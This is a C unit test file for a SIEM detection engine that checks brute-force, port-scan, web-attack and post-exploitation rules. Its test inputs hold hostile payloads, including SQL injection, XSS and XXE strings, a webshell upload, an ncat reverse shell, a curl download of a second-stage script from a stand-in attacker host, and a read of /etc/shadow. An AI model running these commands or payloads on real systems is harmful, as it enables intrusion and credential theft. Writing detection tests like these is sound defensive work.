/* Tests du moteur de detection (domaine B. Coeur).
 * Regles : brute force SSH et port scan (fenetres glissantes).
 * Le temps vient de event->timestamp_ms, jamais de l'horloge.
 */
#include "unity.h"

#include <stdio.h>
#include <string.h>

#include "siem/detection.h"

/* --- Capture des alertes levees par le moteur --- */
#define MAX_CAPTURED 256
static alert_t captured[MAX_CAPTURED];
static size_t captured_count;

static detection_engine_t *eng;

static void on_alert(const alert_t *alert, void *ctx) {
    (void)ctx;
    if (captured_count < MAX_CAPTURED)
        captured[captured_count] = *alert;
    captured_count++;
}

/* Combien d'alertes d'une regle donnee ont ete levees. */
static int count_rule(const char *rule) {
    int n = 0;
    for (size_t i = 0; i < captured_count && i < MAX_CAPTURED; i++)
        if (strcmp(captured[i].rule, rule) == 0)
            n++;
    return n;
}

void setUp(void) {
    captured_count = 0;
    eng = detection_create(on_alert, NULL);
}

void tearDown(void) {
    detection_destroy(eng);
    eng = NULL;
}

/* --- Brute force SSH --- */

static event_t auth_fail(const char *ip, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_AUTH;
    e.type = EVENT_AUTH_FAIL;
    strcpy(e.actor, ip);
    strcpy(e.target, "server01");
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, "Failed password");
    strcpy(e.details_json, "{}");
    return e;
}

void test_bruteforce_raises_one_alert(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.5", 1000 + (int64_t)i * 1000, i + 1);
        TEST_ASSERT_EQUAL_INT(0, detection_process_event(eng, &e));
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(SEVERITY_HIGH, captured[0].severity);
    TEST_ASSERT_EQUAL_INT(5, (int)captured[0].event_count);
    TEST_ASSERT_EQUAL_INT64(1, captured[0].event_ids[0]);
    TEST_ASSERT_EQUAL_INT64(5, captured[0].event_ids[4]);
    TEST_ASSERT_EQUAL_STRING("T1110.001", captured[0].mitre);
}

void test_below_threshold_no_alert(void) {
    for (int i = 0; i < 4; i++) {
        event_t e = auth_fail("203.0.113.5", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, (int)captured_count);
}

void test_slow_attempts_no_alert(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.5", (int64_t)i * 60000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, (int)captured_count);
}

static event_t auth_fail_user(const char *ip, const char *user, int64_t ts_ms, int64_t id) {
    event_t e = auth_fail(ip, ts_ms, id);
    strcpy(e.user_name, user);
    return e;
}

void test_root_bruteforce_raises_ssh_root_bruteforce_not_ssh_bruteforce(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail_user("203.0.113.5", "root", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_root_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("ssh_bruteforce"));
}

void test_admin_bruteforce_still_raises_ssh_bruteforce(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail_user("203.0.113.5", "admin", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("ssh_root_bruteforce"));
}

void test_distinct_usernames_raise_ssh_user_enum(void) {
    const char *users[] = {"root", "admin", "test", "oracle", "ubuntu"};
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail_user("203.0.113.5", users[i], 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_user_enum"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("ssh_root_bruteforce"));
}

void test_two_ips_counted_separately(void) {
    for (int i = 0; i < 4; i++) {
        event_t a = auth_fail("10.0.0.1", 1000 + (int64_t)i * 100, i + 1);
        event_t b = auth_fail("10.0.0.2", 1000 + (int64_t)i * 100, i + 100);
        detection_process_event(eng, &a);
        detection_process_event(eng, &b);
    }
    TEST_ASSERT_EQUAL_INT(0, (int)captured_count);
}

void test_table_full_of_stale_ips_still_tracks_a_fresh_one(void) {
    /* Remplit la table (256 IP, MAX_TRACKED_IPS) avec de l'activite ancienne,
     * puis verifie qu'une IP vraiment nouvelle est quand meme suivie : la
     * plus ancienne doit ceder la place plutot que de bloquer tout nouveau
     * suivi une fois la table pleine. */
    for (int i = 0; i < 256; i++) {
        char ip[32];
        snprintf(ip, sizeof(ip), "198.51.100.%d", i % 256 == 0 ? 1 : i);
        snprintf(ip, sizeof(ip), "10.%d.%d.%d", (i / 65536) % 256, (i / 256) % 256, i % 256);
        event_t e = auth_fail(ip, 1000 + (int64_t)i * 100, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, (int)captured_count);

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.42", 100000 + (int64_t)i * 1000, 1000 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
}

/* --- Port scan --- */

/* Un sondage de port : meme IP, cible "host:port" variable. */
static event_t port_probe(const char *ip, const char *target, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_NETWORK;
    e.type = EVENT_PORT_SCAN;
    strcpy(e.actor, ip);
    strcpy(e.target, target);
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, "SYN probe");
    strcpy(e.details_json, "{}");
    return e;
}

/* 10 ports distincts depuis une IP en quelques s -> une alerte port_scan. */
void test_portscan_raises_one_alert(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("port_scan"));
    for (size_t i = 0; i < captured_count; i++) {
        if (strcmp(captured[i].rule, "port_scan") == 0) {
            TEST_ASSERT_EQUAL_INT(SEVERITY_MEDIUM, captured[i].severity);
            TEST_ASSERT_EQUAL_INT(10, (int)captured[i].event_count);
        }
    }
}

/* Le meme port touche 10 fois -> 1 seule cible distincte, pas un scan. */
void test_same_port_repeated_no_alert(void) {
    for (int i = 0; i < 10; i++) {
        event_t e = port_probe("203.0.113.9", "cible-ssh:22", 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("port_scan"));
}

static event_t service_response(const char *ip, const char *target, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_NETWORK;
    e.type = EVENT_SERVICE_RESPONSE;
    strcpy(e.actor, ip);
    strcpy(e.target, target);
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, "PSH response");
    strcpy(e.details_json, "{}");
    return e;
}

/* --- service_version_scan : connexion menee a bien (PSH) juste apres un scan --- */

void test_service_response_soon_after_a_scan_raises_service_version_scan(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("port_scan"));

    event_t r = service_response("203.0.113.9", "cible-ssh:22", 5000, 100);
    detection_process_event(eng, &r);
    TEST_ASSERT_EQUAL_INT(1, count_rule("service_version_scan"));
}

void test_service_response_without_a_recent_scan_raises_nothing(void) {
    event_t r = service_response("203.0.113.9", "cible-ssh:22", 1000, 1);
    detection_process_event(eng, &r);
    TEST_ASSERT_EQUAL_INT(0, count_rule("service_version_scan"));
}

/* 10 ports distincts mais 1 par minute -> trop etales, pas d'alerte. */
void test_portscan_slow_no_alert(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, (int64_t)i * 60000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("port_scan"));
}

/* --- Correlation : scan PUIS brute force = chaine d'attaque --- */

/* 10 ports sondes puis 5 echecs d'auth, meme IP, rapproches -> une chaine. */
void test_scan_then_bruteforce_is_chained(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 4000 + (int64_t)i * 500, 100 + i);
        detection_process_event(eng, &e);
    }

    TEST_ASSERT_EQUAL_INT(1, count_rule("port_scan"));
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(1, count_rule("attack_chain"));

    for (size_t i = 0; i < captured_count; i++) {
        if (strcmp(captured[i].rule, "attack_chain") == 0) {
            TEST_ASSERT_EQUAL_INT(SEVERITY_HIGH, captured[i].severity);
            TEST_ASSERT_TRUE(captured[i].chain_id != 0);
            /* la chaine couvre les deux phases (scan + brute force) */
            TEST_ASSERT_TRUE(captured[i].event_count > 5);
        }
    }
}

/* Brute force sans scan prealable -> pas de chaine. */
void test_bruteforce_without_scan_no_chain(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 1000 + (int64_t)i * 500, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("attack_chain"));
}

/* Scan puis brute force bien plus tard (hors fenetre de correlation) -> pas de chaine. */
void test_scan_then_late_bruteforce_no_chain(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 600000 + (int64_t)i * 500, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("attack_chain"));
}

/* --- Signatures web (un seul evenement suffit) --- */

static event_t http_request(const char *ip, const char *path, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_WEB;
    e.type = EVENT_HTTP_REQUEST;
    strcpy(e.actor, ip);
    strcpy(e.target, path);
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, "GET");
    strcpy(e.details_json, "{\"method\":\"GET\",\"status\":200,\"size\":10}");
    return e;
}

/* --- Id MITRE ATT&CK porte par l'alerte --- */

void test_alerts_carry_their_mitre_attck_id(void) {
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("port_scan"));
    for (size_t i = 0; i < captured_count; i++) {
        if (strcmp(captured[i].rule, "port_scan") == 0)
            TEST_ASSERT_EQUAL_STRING("T1046", captured[i].mitre);
    }

    event_t cmdi = http_request("203.0.113.9", "/ping?host=127.0.0.1;id", 2000, 50);
    detection_process_event(eng, &cmdi);
    for (size_t i = 0; i < captured_count; i++) {
        if (strcmp(captured[i].rule, "cmd_injection") == 0)
            TEST_ASSERT_EQUAL_STRING("T1059", captured[i].mitre);
    }
}

void test_unmapped_rule_has_empty_mitre(void) {
    /* attack_chain correlates two phases, it is not a single MITRE
     * technique: no id fits, so the field stays empty rather than forcing
     * one of the two phases' ids. */
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 1800 + (int64_t)i * 500, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("attack_chain"));
    for (size_t i = 0; i < captured_count; i++) {
        if (strcmp(captured[i].rule, "attack_chain") == 0)
            TEST_ASSERT_EQUAL_STRING("", captured[i].mitre);
    }
}

static event_t http_post_with_body(const char *ip, const char *path, const char *body,
                                   int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_WEB;
    e.type = EVENT_HTTP_REQUEST;
    strcpy(e.actor, ip);
    strcpy(e.target, path);
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, "POST");
    snprintf(e.details_json, sizeof(e.details_json),
             "{\"method\":\"POST\",\"status\":200,\"size\":10}");
    strcpy(e.http_body, body);
    return e;
}

/* --- Signatures portees par le corps d'une requete POST --- */

void test_sqli_login_quote_in_body_raises_alert(void) {
    event_t e =
        http_post_with_body("203.0.113.9", "/login", "username=admin'--&password=x", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("sqli_login"));
}

void test_ordinary_login_post_no_sqli_login_alert(void) {
    event_t e =
        http_post_with_body("203.0.113.9", "/login", "username=alice&password=hunter2", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("sqli_login"));
}

void test_xss_stored_payload_in_body_raises_alert(void) {
    event_t e = http_post_with_body(
        "203.0.113.9", "/comment", "body=%3Cscript%3Ealert(document.cookie)%3C/script%3E", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("xss_stored"));
}

void test_xxe_payload_in_body_raises_alert(void) {
    event_t e = http_post_with_body(
        "203.0.113.9", "/xml",
        "<?xml version=1.0?><!DOCTYPE r [<!ENTITY x SYSTEM file:///etc/passwd>]><r>&x;</r>", 1000,
        1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("xxe"));
}

void test_webshell_upload_in_body_raises_alert(void) {
    event_t e = http_post_with_body("203.0.113.9", "/upload",
                                    "Content-Disposition: form-data; filename=shell.php", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("file_upload_webshell"));
}

void test_webshell_upload_with_a_long_multipart_preamble_still_raises_alert(void) {
    /* Un vrai corps multipart (boundary + en-tetes, guillemets echappes en
     * \x22 comme le fait nginx) place "filename=" bien au-dela de 128
     * octets : le tampon du corps ne doit pas le couper avant. */
    event_t e = http_post_with_body(
        "203.0.113.9", "/upload",
        "--------------------------fc94698477c3b5cb\\x0D\\x0AContent-Disposition: "
        "form-data; name=\\x22a-rather-long-field-name-on-purpose\\x22; "
        "filename=\\x22shell.php\\x22\\x0D\\x0AContent-Type: "
        "application/x-php\\x0D\\x0A\\x0D\\x0A<?php echo 1; ?>",
        1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("file_upload_webshell"));
}

void test_ordinary_upload_no_webshell_alert(void) {
    event_t e = http_post_with_body("203.0.113.9", "/upload",
                                    "Content-Disposition: form-data; filename=photo.jpg", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("file_upload_webshell"));
}

void test_default_login_credentials_raise_alert(void) {
    event_t e =
        http_post_with_body("203.0.113.9", "/login", "username=admin&password=admin", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("default_login"));
}

void test_ordinary_credentials_no_default_login_alert(void) {
    event_t e =
        http_post_with_body("203.0.113.9", "/login", "username=alice&password=hunter2", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("default_login"));
}

void test_sql_injection_payload_raises_alert(void) {
    event_t e =
        http_request("203.0.113.9",
                     "/vulnerabilities/sqli/?id=1%27%20OR%20%271%27%3D%271&Submit=Submit", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("sql_injection"));
}

void test_sqli_union_on_a_generic_endpoint_raises_sqli_union(void) {
    event_t e = http_request("203.0.113.9",
                             "/product?id=1%20UNION%20SELECT%20username,password%20FROM%20users--",
                             1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("sqli_union"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("sql_injection"));
}

void test_union_on_the_known_vulnerable_endpoint_still_raises_sql_injection(void) {
    event_t e =
        http_request("203.0.113.9",
                     "/vulnerabilities/sqli/"
                     "?id=1%27%20UNION%20SELECT%20user,password%20FROM%20users--%20-&Submit=Submit",
                     1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("sql_injection"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("sqli_union"));
}

void test_ordinary_request_no_sql_injection_alert(void) {
    event_t e = http_request("203.0.113.9", "/product?id=42", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("sql_injection"));
}

void test_xss_reflected_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("xss_reflected"));
}

void test_path_traversal_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/files/../../../../etc/passwd", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("path_traversal"));
}

void test_lfi_null_byte_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/index.php?page=/etc/passwd%00", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("lfi"));
}

void test_lfi_obfuscated_traversal_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/?file=....//....//....//etc/passwd", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("lfi"));
}

void test_path_traversal_payload_does_not_raise_lfi(void) {
    event_t e = http_request("203.0.113.9", "/files/../../../../etc/passwd", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("lfi"));
}

void test_ssti_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/greet?name=%7B%7B7*7%7D%7D", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssti"));
}

void test_open_redirect_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/redirect?url=https://evil.example", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("open_redirect"));
}

void test_cmd_injection_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/ping?host=127.0.0.1;id", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("cmd_injection"));
}

void test_cmd_injection_encoded_pipe_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/ping?host=127.0.0.1%7Cwhoami", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("cmd_injection"));
}

void test_ordinary_request_no_cmd_injection_alert(void) {
    event_t e = http_request("203.0.113.9", "/ping?host=127.0.0.1", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("cmd_injection"));
}

void test_git_dump_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/.git/config", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("git_dump"));
}

void test_backup_hunt_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/backup.tar.gz", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("backup_hunt"));
}

void test_api_enum_payload_raises_alert(void) {
    event_t e = http_request("203.0.113.9", "/swagger.json", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("api_enum"));
}

/* --- idor_enum : ids numeriques distincts sur le meme gabarit de chemin --- */

void test_idor_enum_raises_one_alert(void) {
    const char *ids[] = {"1", "2", "3", "4", "5"};
    for (int i = 0; i < 5; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/api/users/%s", ids[i]);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("idor_enum"));
}

void test_idor_enum_also_catches_the_query_string_form(void) {
    const char *ids[] = {"1", "2", "3", "4", "5"};
    for (int i = 0; i < 5; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/account?id=%s", ids[i]);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("idor_enum"));
}

void test_few_distinct_ids_no_idor_enum_alert(void) {
    const char *ids[] = {"1", "2"};
    for (int i = 0; i < 2; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/api/users/%s", ids[i]);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("idor_enum"));
}

void test_repeating_the_same_id_does_not_count_twice(void) {
    for (int i = 0; i < 6; i++) {
        event_t e = http_request("203.0.113.9", "/api/users/1", 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("idor_enum"));
}

/* --- web_scan : beaucoup de chemins distincts depuis une IP, vite --- */

void test_web_scan_raises_one_alert(void) {
    for (int i = 0; i < 12; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/probe%d", i);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 50, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("web_scan"));
}

void test_few_distinct_paths_no_web_scan_alert(void) {
    for (int i = 0; i < 3; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/probe%d", i);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 50, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("web_scan"));
}

/* --- dir_enum : volume bien plus eleve que web_scan (wordlist complet) --- */

void test_dir_enum_raises_one_alert_on_a_large_distinct_path_burst(void) {
    for (int i = 0; i < 110; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/word%d", i);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 10, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("dir_enum"));
}

void test_web_scan_sized_burst_does_not_raise_dir_enum(void) {
    /* web_scan.sh ne probe qu'une liste fixe d'une bonne 70aine de chemins :
     * pas assez pour etre confondu avec un dictionnaire gobuster complet. */
    for (int i = 0; i < 75; i++) {
        char path[32];
        snprintf(path, sizeof(path), "/known%d", i);
        event_t e = http_request("203.0.113.9", path, 1000 + (int64_t)i * 10, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("dir_enum"));
    TEST_ASSERT_TRUE(count_rule("web_scan") > 0);
}

/* --- http_login_bruteforce : beaucoup de POST sur le meme chemin --- */

static event_t http_post(const char *ip, const char *path, int64_t ts_ms, int64_t id) {
    event_t e = http_request(ip, path, ts_ms, id);
    strcpy(e.details_json, "{\"method\":\"POST\",\"status\":401,\"size\":10}");
    return e;
}

void test_http_login_bruteforce_raises_one_alert(void) {
    for (int i = 0; i < 10; i++) {
        event_t e = http_post("203.0.113.9", "/login", 1000 + (int64_t)i * 100, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("http_login_bruteforce"));
}

void test_few_login_posts_no_bruteforce_alert(void) {
    for (int i = 0; i < 3; i++) {
        event_t e = http_post("203.0.113.9", "/login", 1000 + (int64_t)i * 100, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("http_login_bruteforce"));
}

/* --- Signatures post-exploitation (agent.jsonl) --- */

static event_t new_process(const char *host, const char *cmdline, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_AGENT;
    e.type = EVENT_NEW_PROCESS;
    strcpy(e.actor, host);
    strcpy(e.target, "/bin/sh");
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, cmdline);
    snprintf(e.details_json, sizeof(e.details_json), "{\"cmdline\":\"%s\"}", cmdline);
    return e;
}

static event_t outbound_conn(const char *host, const char *dest, int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_AGENT;
    e.type = EVENT_OUTBOUND_CONN;
    strcpy(e.actor, host);
    strcpy(e.target, dest);
    e.severity = SEVERITY_LOW;
    strcpy(e.raw, "outbound");
    strcpy(e.details_json, "{}");
    return e;
}

static event_t new_process_with_exe(const char *host, const char *exe, const char *cmdline,
                                    int64_t ts_ms, int64_t id) {
    event_t e = {0};
    e.id = id;
    e.timestamp_ms = ts_ms;
    e.source = SOURCE_AGENT;
    e.type = EVENT_NEW_PROCESS;
    strcpy(e.actor, host);
    strcpy(e.target, exe);
    e.severity = SEVERITY_INFO;
    strcpy(e.raw, cmdline);
    snprintf(e.details_json, sizeof(e.details_json), "{\"cmdline\":\"%s\"}", cmdline);
    strcpy(e.process_executable, exe);
    return e;
}

/* --- "Jamais vu avant" : premiere execution d'un binaire, premiere
 * destination contactee, sur un hote (base d'un comportement attendu). --- */

void test_first_execution_of_a_binary_raises_new_process_seen(void) {
    event_t e =
        new_process_with_exe("poste", "/usr/bin/ncat", "ncat -e /bin/sh 10.0.0.9 4444", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("new_process_seen"));
}

void test_same_binary_again_does_not_repeat_new_process_seen(void) {
    event_t e1 = new_process_with_exe("poste", "/usr/bin/ncat", "ncat -l 4444", 1000, 1);
    event_t e2 =
        new_process_with_exe("poste", "/usr/bin/ncat", "ncat -e /bin/sh 10.0.0.9 4444", 2000, 2);
    detection_process_event(eng, &e1);
    detection_process_event(eng, &e2);
    TEST_ASSERT_EQUAL_INT(1, count_rule("new_process_seen"));
}

void test_first_contact_with_a_destination_raises_new_destination_seen(void) {
    event_t e = outbound_conn("poste", "203.0.113.50:443", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("new_destination_seen"));
}

void test_same_destination_again_does_not_repeat_new_destination_seen(void) {
    event_t e1 = outbound_conn("poste", "203.0.113.50:443", 1000, 1);
    event_t e2 = outbound_conn("poste", "203.0.113.50:443", 2000, 2);
    detection_process_event(eng, &e1);
    detection_process_event(eng, &e2);
    TEST_ASSERT_EQUAL_INT(1, count_rule("new_destination_seen"));
}

void test_host_recon_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "uname -a", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("host_recon"));
}

void test_network_discovery_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "ss -tunap", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("network_discovery"));
}

void test_credential_access_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "cat /etc/shadow", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("credential_access"));
}

void test_privilege_escalation_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "find / -maxdepth 4 -perm -4000 -type f", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("privilege_escalation"));
}

void test_defense_evasion_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "shred -u /tmp/fake.log", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("defense_evasion"));
}

void test_suspicious_download_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "curl -s -o /tmp/x/stage2.sh http://attaquant:8080/stage2.sh",
                            1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("suspicious_download"));
}

void test_persistence_cron_cmdline_raises_alert(void) {
    event_t e = new_process("poste", "crontab -", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("persistence_cron"));
}

void test_ordinary_process_no_postex_alert(void) {
    event_t e = new_process("poste", "ls -la", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, (int)captured_count);
}

void test_lateral_movement_ssh_connection_raises_alert(void) {
    event_t e = outbound_conn("poste", "172.18.0.5:22", 1000, 1);
    detection_process_event(eng, &e);
